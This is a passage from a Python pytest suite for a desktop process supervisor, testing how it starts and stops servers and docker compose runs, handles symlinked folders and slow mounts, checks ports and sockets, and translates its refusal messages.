    real = supervisor.trust.is_confirmed

    def then_a_file_appears(*asked) -> bool:
        answer = real(*asked)
        (composed / "compose.override.yaml").write_text("services: {}\n")
        return answer

    monkeypatch.setattr(supervisor.trust, "is_confirmed", then_a_file_appears)
    done = _Done()

    supervisor.compose_up(composed, "demo", UP, None, done)
    (composed / "finish").touch()

    assert done.event.wait(30)
    text = supervisor.log_path_for(composed, "demo").read_text(encoding="utf-8")
    assert "args compose --file compose.yaml up" in text


def test_docker_s_own_settings_folder_must_be_absolute(monkeypatch) -> None:
    """LWSM-1628 § 4.7: docker runs its plugins from that folder, and a relative
    one would be looked for in the project's."""
    monkeypatch.setenv("DOCKER_CONTEXT", "remote")
    for folder, passed in ((".docker", None), ("/etc/docker", "/etc/docker")):
        monkeypatch.setenv("DOCKER_CONFIG", folder)
        env = supervisor_module.docker_env()
        assert (env.get("DOCKER_CONFIG"), env["DOCKER_CONTEXT"]) == (passed, "remote")


def test_a_compose_command_is_never_run_as_typed(
    supervisor: Supervisor, composed: Path
) -> None:
    """INV-5 of LWSM-1628: `start` would run it without its files' names."""
    confirmed(supervisor, composed)
    with pytest.raises(supervisor_module.SupervisorError):
        supervisor.start(composed, "demo", UP, None)
    assert not (composed / "pids").exists()


def test_a_stop_says_when_the_socket_s_folder_did_not_answer(tmp_path: Path) -> None:
    """LWSM-1638: not "stopped cleanly", which nobody saw."""
    probe = SocketProbe()
    probe.unanswered = frozenset({SOCKET})
    sup = Supervisor(probe=probe, log_dir=tmp_path / "logs")
    managed = mock.Mock(port=None, socket=SOCKET)
    managed.name = "demo"
    try:
        said = sup._port_after_stop(managed)
    finally:
        sup.close()

    assert said == (False, f"could not check {SOCKET} after stopping")


# --- LWSM-1635: a link led elsewhere, and a quit with stops at work -------------


def test_a_stop_reaches_the_server_held_under_a_folder_that_became_a_link(
    supervisor: Supervisor, project: Path
) -> None:
    """It was looked for in the folder the link names now, where nothing runs, and
    the Stop came back as one that had worked.

    Dies on resolving a path that is already one the server is held under."""
    folder = project.resolve()
    argv = ("./start.sh",)
    write_launcher(folder, "sleep 30\n")
    supervisor.trust.confirm(folder, launcher_fingerprint(folder, argv))
    managed = supervisor.start(folder, name="demo", argv=list(argv), port=None)
    moved = folder.with_name("moved")
    folder.rename(moved)
    folder.symlink_to(moved)
    assert not supervisor.exited(folder)
    assert supervisor.owns_pid(folder, managed.pid)

    outcome = supervisor.stop_async(folder).result(timeout=20)

    assert outcome.terminated
    assert supervisor.running() == frozenset()


def test_a_stop_with_nothing_to_stop_is_in_the_log(
    supervisor: Supervisor, project: Path, caplog
) -> None:
    with caplog.at_level("INFO", logger=supervisor_module.log.name):
        assert supervisor.stop(project) == supervisor_module.StopOutcome()
    assert "nothing to stop" in caplog.text


def test_no_question_about_a_project_resolves_its_folder_under_the_lock(
    supervisor: Supervisor, project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The window asks for each row it draws. On a mount that stopped answering,
    the first held the lock, and with it every start, stop and poll.

    Dies on resolving inside it, and on a resolve with no limit."""
    asked: list[Path] = []

    def resolve(path: Path) -> None:
        asked.append(path)
        for lock in (supervisor._registry.lock, supervisor._actions_lock):
            assert lock.acquire(blocking=False), "resolved under the lock"
            lock.release()
        # What a resolve that did not answer in time returns.

    supervisor._registry.stopping.add(project / "other")
    monkeypatch.setattr(supervisor_module.boundedpath, "resolve", resolve)
    monkeypatch.setattr(
        Path, "resolve", lambda *_a, **_k: pytest.fail("resolved with no limit")
    )
    assert not supervisor.exited(project)
    assert not supervisor.action_running(project)
    assert asked


def test_every_stop_gets_its_grace_at_once(
    supervisor: Supervisor, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A quit waits for them all. Four at a time, twelve servers that ignore
    SIGTERM held it for three graces.

    Dies on a few threads for them all."""
    many = 12
    together = threading.Barrier(many)

    def stop(*_args: object, **_kwargs: object):
        together.wait(5)
        return supervisor_module.StopOutcome()

    monkeypatch.setattr(supervisor, "stop", stop)
    waiting = [supervisor.stop_async(tmp_path / str(n)) for n in range(many)]
    for one in waiting:
        one.result(timeout=10)


@pytest.mark.parametrize("closing", [False, True])
def test_a_quit_does_not_look_at_the_port_after_a_stop(
    supervisor: Supervisor, project: Path, closing: bool
) -> None:
    """Nobody is left to be told, and the port table may be slow to read."""
    argv = ("./start.sh",)
    write_launcher(project, "sleep 30\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, argv))
    supervisor.start(project, name="demo", argv=list(argv), port=5005)
    asked: list[bool] = []
    supervisor._probe = mock.Mock(
        snapshot=lambda *_a: asked.append(True) or PortSnapshot(frozenset())
    )
    supervisor._closing = closing

    assert supervisor.stop(project).terminated

    supervisor._closing = False
    assert asked == ([] if closing else [True])


def test_the_window_s_question_for_each_row_never_looks_at_the_disk(
    supervisor: Supervisor, project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """It asks at every redraw, for every row, on its own thread. With one stop at
    work, each folder on a share that is down cost it two seconds.

    Dies on resolving the folder, within a time limit or not."""
    held = project.resolve()
    supervisor._registry.stopping.add(held)

    def disk(*_a, **_k) -> None:
        pytest.fail("asked the disk")

    monkeypatch.setattr(supervisor_module.boundedpath, "resolve", disk)
    monkeypatch.setattr(Path, "resolve", disk)
    monkeypatch.setattr(os.path, "realpath", disk)
    assert supervisor.is_stopping(held)
    assert not supervisor.is_stopping(project / "other")
    assert not supervisor.compose_up_running(project / "other")
    supervisor._registry.stopping.discard(held)


@pytest.mark.integration
def test_a_compose_start_is_found_by_the_link_it_was_asked_through(
    supervisor: Supervisor, composed: Path, tmp_path: Path
) -> None:
    """Led to another folder since, the link named no `up`: the row lost its Stop
    and the start ran on. The folder itself still starts nothing twice.

    Dies on looking the `up` up by what the link names now."""
    confirmed(supervisor, composed)
    link, other = tmp_path / "link", tmp_path / "elsewhere"
    other.mkdir()
    link.symlink_to(composed)
    done = _Done()
    supervisor.compose_up(link, "demo", UP, None, done)
    with pytest.raises(AlreadyRunning):
        supervisor.compose_up(composed, "demo", UP, None, done)
    link.unlink()
    link.symlink_to(other)

    assert supervisor.compose_up_running(link)
    supervisor.stop_compose_up(link)

    assert done.event.wait(20) and done.outcome.stopped
    assert not supervisor.compose_up_running(link)


# --- LWSM-1478: what the window can say in the user's language -----------------


def _start_refusal(sup: Supervisor, project: Path) -> str:
    with pytest.raises(AlreadyRunning) as refused:
        sup.start(project, name="demo", argv=["./start.sh"], port=None)
    return why(refused.value)


@pytest.mark.gui
def test_a_start_refused_for_an_earlier_one_is_told_in_the_users_language(
    qapp, supervisor: Supervisor, project: Path
) -> None:
    key = project.resolve()
    registry = supervisor._registry
    registry.starting.add(key)
    starting = _start_refusal(supervisor, project)
    registry.starting.clear()
    registry.stopping.add(key)
    stopping = _start_refusal(supervisor, project)
    registry.stopping.clear()
    registry.stragglers[key] = [psutil.Process()]
    left = _start_refusal(supervisor, project)
    registry.stragglers.clear()

    assert starting == "demo is already running under this manager"
    assert stopping == "demo is still stopping"
    assert left == (
        "demo: 1 process(es) survived the last stop and are still running: "
        f"{os.getpid()}"
    )
    with core_translated():
        for said in (starting, stopping, left):
            assert shown(said) == f"<{said}>"


@pytest.mark.gui
def test_a_taken_port_or_socket_is_told_in_the_users_language(qapp) -> None:
    with core_translated():
        for refusal, said in (
            (PortAlreadyBound(8000, 7), "port 8000 is already bound"),
            (SocketAlreadyBound(SOCKET, 7), f"socket {SOCKET} is already in use"),
        ):
            assert str(refusal) == said
            assert shown(why(refusal)) == f"<{said}>"
            assert refusal.holder == 7


@pytest.mark.gui
def test_a_command_refused_is_told_in_the_users_language(
    qapp, tmp_path: Path, project: Path
) -> None:
    sup = Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs")

    def refusal() -> str:
        with pytest.raises(SupervisorError) as refused:
            sup.run_action(
                project,
                "demo",
                "x",
                ("true",),
                None,
                timeout=1,
                on_done=lambda _: None,
            )
        return why(refused.value)

    sup._actions[project.resolve()] = mock.sentinel.running
    running = refusal()
    sup._actions.clear()
    sup.close()
    closing = refusal()

    assert running == "demo is already running a command"
    assert closing == "the app is closing"
    with core_translated():
        assert shown(running) == f"<{running}>"
        assert shown(closing) == f"<{closing}>"


@pytest.mark.gui
@pytest.mark.integration
def test_every_part_of_a_stop_warning_is_translated(
    qapp, supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """Three warnings joined, the first with the probe's own reason inside it."""

    class Unreadable:
        def snapshot(self, sockets: Collection[str] = ()) -> PortSnapshot:
            raise ProbeError(Message("no table: %1", "gone"))

    def escalate(key, managed, members, grace, on_wait, unsignalled):
        unsignalled.append(4242424)
        return [], [77]

    write_launcher(project, "exit 0\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    managed.port = 9999
    monkeypatch.setattr(supervisor, "_probe", Unreadable())
    monkeypatch.setattr(supervisor, "_escalate", escalate)
    warning = supervisor.stop(project).warning

    port = "could not check port 9999 after stopping"
    refused = "demo stopped, but 1 process(es) could not be signalled: 4242424"
    left = "demo stopped, but 1 process(es) in its group were still running"
    assert warning == f"{port}: no table: gone; {refused}; {left} afterwards: [77]"
    with core_translated():
        assert shown(warning) == (
            f"<<<{port}: <no table: gone>>; <{refused}>>; <{left} afterwards: [77]>>"
        )


@pytest.mark.gui
def test_a_port_or_socket_left_bound_is_told_in_the_users_language(
    qapp, tmp_path: Path
) -> None:
    probe = SocketProbe(held=True)
    sup = Supervisor(probe=probe, log_dir=tmp_path / "logs")
    managed = mock.Mock(socket=None, port=3000)
    managed.name = "demo"
    port = sup._port_after_stop(managed)[1]
    held = sup._socket_after_stop("demo", SOCKET)[1]
    probe.read = False
    unread = sup._socket_after_stop("demo", SOCKET)[1]
    probe.failure = ProbeError(Message("no table: %1", "gone"))
    failed = sup._socket_after_stop("demo", SOCKET)[1]
    sup.close()

    assert port == (
        "demo stopped, but port 3000 is still bound; "
        "nothing was signalled for whatever holds it"
    )
    assert held == f"demo stopped, but {SOCKET} is still in use"
    assert unread == f"could not check {SOCKET} after stopping"
    assert failed == f"{unread}: no table: gone"
    with core_translated():
        for said in (port, held, unread):
            assert shown(said) == f"<{said}>"
        assert shown(failed) == f"<{unread}: <no table: gone>>"
